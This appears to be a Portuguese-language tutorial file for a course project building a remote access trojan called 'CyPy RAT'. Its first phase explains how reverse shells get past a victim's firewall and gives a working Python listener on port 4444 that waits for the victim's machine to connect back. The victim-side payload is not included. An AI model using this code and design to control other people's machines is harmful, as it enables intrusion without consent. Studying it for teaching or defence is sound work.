"""
Projeto Final: O "CyPy RAT" (Remote Access Trojan)

Fase 1: O Aperto de Mão (Handshake)

O Conceito: Reverse Shell vs. Bind Shell Antes de escrever uma linha de código, você precisa entender a arquitetura.
Normalmente, um servidor (como o Google) fica parado esperando você conectar. Isso é normal. Mas se você tentar conectar
no computador de uma vítima, o Firewall dela vai bloquear a entrada.
A Solução: Conexão Reversa Em vez de nós conectarmos neles, nós fazemos o vírus (Payload) conectar em nós.
Firewalls geralmente bloqueiam quem entra, mas deixam passar quem sai (para que o usuário possa acessar a internet).

Nesta arquitetura:
O Atacante (Você): Age como Servidor (Fica ouvindo na porta 4444).
A Vítima (Alvo): Age como Cliente (Inicia a conexão para o seu IP).

Este script roda na SUA máquina. Ele ficará esperando a vítima "ligar para casa".
Salve como listener.py.
"""
import socket


class Listener:
    def __init__(self, ip, port):
        # 1. Cria o Socket (IPv4, TCP)
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        # 2. Configura a opção para reusar o endereço (evita erro de "Address already in use")
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        # 3. Bind: Amarra o socket ao nosso IP e Porta
        listener.bind((ip, port))

        # 4. Listen: Começa a ouvir (backlog de 0 conexões pendentes)
        listener.listen(0)
        print(f"[*] Aguardando conexões em {ip}:{port}...")

        # 5. Accept: Trava o script aqui até alguém conectar
        # connection = o objeto socket para enviar/receber dados
        # address = o IP e porta de quem conectou
        self.connection, address = listener.accept()
        print(f"[+] Conexão Estabelecida com {address[0]}!")

    def run(self):
        # Por enquanto, apenas mantém a conexão aberta e fecha logo depois
        while True:
            try:
                # Recebe uma mensagem de boas-vindas da vítima (apenas teste)
                msg = self.connection.recv(1024).decode()
                print(f"[Vítima diz]: {msg}")

                # Se funcionar, quebra o loop para encerrar o teste
                break
            except Exception as e:
                print(f"[-] Erro: {e}")
                break


if __name__ == "__main__":
    # 0.0.0.0 significa "ouvir em todas as interfaces de rede"
    my_listener = Listener("0.0.0.0", 4444)
    my_listener.run()

"""
A parte da vítima está em outro arquivo
"""